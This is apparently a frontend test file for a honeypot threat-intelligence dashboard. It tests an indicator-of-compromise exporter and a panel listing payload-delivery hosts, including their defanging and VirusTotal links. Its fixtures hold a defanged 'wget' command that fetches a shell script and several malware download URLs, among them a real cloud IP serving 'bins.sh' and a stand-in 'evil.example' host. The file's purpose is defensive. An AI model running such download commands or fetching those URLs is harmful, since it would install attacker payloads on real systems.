import { describe, it, expect, vi, afterEach } from "vitest";
import { render, screen, fireEvent, waitFor } from "@testing-library/react";
import IocExport from "../components/IocExport";
import PayloadInfraPanel from "../components/PayloadInfraPanel";
import { defangUrl } from "../lib/defang";

describe("IocExport", () => {
  const endpoint = "/api/public/cowrie/iocs";
  afterEach(() => vi.restoreAllMocks());

  const withClipboard = () => {
    const writeText = vi.fn(() => Promise.resolve());
    Object.defineProperty(navigator, "clipboard", { value: { writeText }, configurable: true });
    return writeText;
  };

  it("offers both raw and defanged copies, plus file downloads", () => {
    render(<IocExport endpoint={endpoint} />);
    expect(screen.getByRole("button", { name: /copy ips/i })).toBeInTheDocument();
    expect(screen.getByRole("button", { name: /copy defanged ips/i })).toBeInTheDocument();
    expect(screen.getByRole("button", { name: /copy commands/i })).toBeInTheDocument();
    expect(screen.getByRole("button", { name: /copy defanged commands/i })).toBeInTheDocument();
    expect(screen.getByRole("button", { name: /copy sha-256/i })).toBeInTheDocument();
    // Downloads are real links so right-click / save-as behaves normally.
    // One CSV per section: IPs, commands, hashes.
    expect(screen.getAllByRole("link", { name: /csv/i }).length).toBe(3);
  });

  it("asks the API for commands, and for the defanged variant of them", async () => {
    const writeText = withClipboard();
    global.fetch = vi.fn(() =>
      Promise.resolve({ ok: true, text: () => Promise.resolve("# header\nwget hxxp://1.2.3[.]4/b.sh\n") })
    );
    render(<IocExport endpoint={endpoint} />);
    fireEvent.click(screen.getByRole("button", { name: /copy defanged commands/i }));
    await waitFor(() => expect(writeText).toHaveBeenCalled());
    const requested = String(global.fetch.mock.calls[0][0]);
    expect(requested).toContain("type=commands");
    expect(requested).toContain("defang=1");
    expect(requested).toContain("format=txt");
  });

  it("asks the API for the defanged variant rather than mangling text locally", async () => {
    const writeText = withClipboard();
    global.fetch = vi.fn(() =>
      Promise.resolve({ ok: true, text: () => Promise.resolve("# header\n1.2.3[.]4\n") })
    );
    render(<IocExport endpoint={endpoint} />);
    fireEvent.click(screen.getByRole("button", { name: /copy defanged ips/i }));
    await waitFor(() => expect(global.fetch).toHaveBeenCalled());
    const url = String(global.fetch.mock.calls[0][0]);
    expect(url).toContain("defang=1");
    expect(url).toContain("format=txt");
    await waitFor(() => expect(writeText).toHaveBeenCalledWith("1.2.3[.]4"));
  });

  it("strips the comment header when copying, since a block list wants indicators", async () => {
    const writeText = withClipboard();
    global.fetch = vi.fn(() =>
      Promise.resolve({
        ok: true,
        text: () => Promise.resolve("# hunajapannu.fi\n# window: 24h\n#\n1.2.3.4\n5.6.7.8\n"),
      })
    );
    render(<IocExport endpoint={endpoint} />);
    fireEvent.click(screen.getByRole("button", { name: /copy ips/i }));
    await waitFor(() => expect(writeText).toHaveBeenCalledWith("1.2.3.4\n5.6.7.8"));
  });

  it("changes the window without losing the format", () => {
    render(<IocExport endpoint={endpoint} />);
    fireEvent.click(screen.getByRole("button", { name: "7d" }));
    const csv = screen.getAllByRole("link", { name: /csv/i })[0];
    expect(csv.getAttribute("href")).toContain("hours=168");
    expect(csv.getAttribute("href")).toContain("format=csv");
  });

  it("says so when the clipboard is unavailable instead of failing silently", async () => {
    Object.defineProperty(navigator, "clipboard", { value: undefined, configurable: true });
    global.fetch = vi.fn(() => Promise.resolve({ ok: true, text: () => Promise.resolve("1.2.3.4") }));
    render(<IocExport endpoint={endpoint} />);
    fireEvent.click(screen.getByRole("button", { name: /copy ips/i }));
    expect(await screen.findByRole("alert")).toHaveTextContent(/download links still work/i);
  });
});

describe("PayloadInfraPanel", () => {
  const props = {
    hosts: [
      { host: "35.237.91.38", is_ip: true, country_iso: "US", asn: 15169,
        org: "GOOGLE-CLOUD-PLATFORM", url_count: 44, attempts: 120,
        first_seen: "2026-07-01T00:00:00Z",
        urls: ["http://35.237.91.38/bins.sh", "http://35.237.91.38/arm7"] },
      { host: "evil.example", is_ip: false, country_iso: null, asn: null, org: null,
        url_count: 1, attempts: 3, first_seen: "2026-08-01T00:00:00Z",
        urls: ["http://evil.example/x.sh"] },
    ],
    error: "", loading: false, total: 2,
    formatNumber: (n) => Number(n).toLocaleString("en-GB"),
    formatDate: (d) => String(d).slice(0, 10),
  };

  it("defangs hosts and URLs so a live malware link is never clickable", () => {
    // This page may be open on a work machine. Rendering a live payload URL as
    // a link would be a poor thing to do to a visitor.
    const { container } = render(<PayloadInfraPanel {...props} />);
    expect(screen.getByText("35.237.91[.]38")).toBeInTheDocument();
    const links = [...container.querySelectorAll("a")].map((a) => a.getAttribute("href"));
    expect(links.some((h) => h.includes("bins.sh"))).toBe(false);
  });

  it("flags cloud-hosted delivery, which IP reputation will not catch", () => {
    render(<PayloadInfraPanel {...props} />);
    expect(screen.getByText(/IP reputation will not flag this/i)).toBeInTheDocument();
  });

  it("does not flag a host that is not on a cloud provider", () => {
    render(<PayloadInfraPanel {...props} hosts={[props.hosts[1]]} />);
    expect(screen.queryByText(/IP reputation will not flag/i)).toBeNull();
  });

  it("offers a VirusTotal pivot for addresses but not for names", () => {
    const { container } = render(<PayloadInfraPanel {...props} />);
    const vt = [...container.querySelectorAll("a")].filter((a) =>
      a.getAttribute("href").includes("virustotal.com")
    );
    expect(vt).toHaveLength(1);
    expect(vt[0].getAttribute("href")).toBe(
      "https://www.virustotal.com/gui/ip-address/35.237.91.38"
    );
  });

  it("shows the attribution it has, and says so when it has none", () => {
    render(<PayloadInfraPanel {...props} />);
    expect(screen.getByText(/AS15169 · GOOGLE-CLOUD-PLATFORM · US/)).toBeInTheDocument();
    expect(screen.getByText("hostname")).toBeInTheDocument();
  });

  it("keeps the URL list collapsed so hosts stay scannable", () => {
    const { container } = render(<PayloadInfraPanel {...props} />);
    expect(container.querySelectorAll("details").length).toBe(2);
    expect(screen.getAllByText("show URLs").length).toBe(2);
  });

  // The backend has the same function in lib/urls.js with its own tests. The
  // two builds share no module, so these cases are the guard against drift.
  it("defangs an address the same way whether or not it carries a port", () => {
    // Production shipped both forms in one export: the port rode along in the
    // host capture, failed the address test, and every dot got bracketed.
    expect(defangUrl("http://106.13.23.149/linux")).toBe("hxxp://106.13.23[.]149/linux");
    expect(defangUrl("http://106.13.23.149:6819/linux")).toBe("hxxp://106.13.23[.]149:6819/linux");
    expect(defangUrl("http://evil.example:8080/x")).toBe("hxxp://evil[.]example:8080/x");
  });

  it("leaves the payload path alone so the indicator stays readable", () => {
    expect(defangUrl("http://1.2.3.4/bins.sh")).toBe("hxxp://1.2.3[.]4/bins.sh");
    expect(defangUrl("https://raw.githubusercontent.com/a/b.sh")).toBe(
      "hxxps://raw[.]githubusercontent[.]com/a/b.sh"
    );
  });

  it("distinguishes no data from a failure", () => {
    const { rerender } = render(<PayloadInfraPanel {...props} hosts={[]} total={0} />);
    expect(screen.getByText(/no download URLs captured/i)).toBeInTheDocument();
    rerender(<PayloadInfraPanel {...props} hosts={[]} total={0} error="boom" />);
    expect(screen.getByText(/failed to load payload hosts: boom/i)).toBeInTheDocument();
  });
});
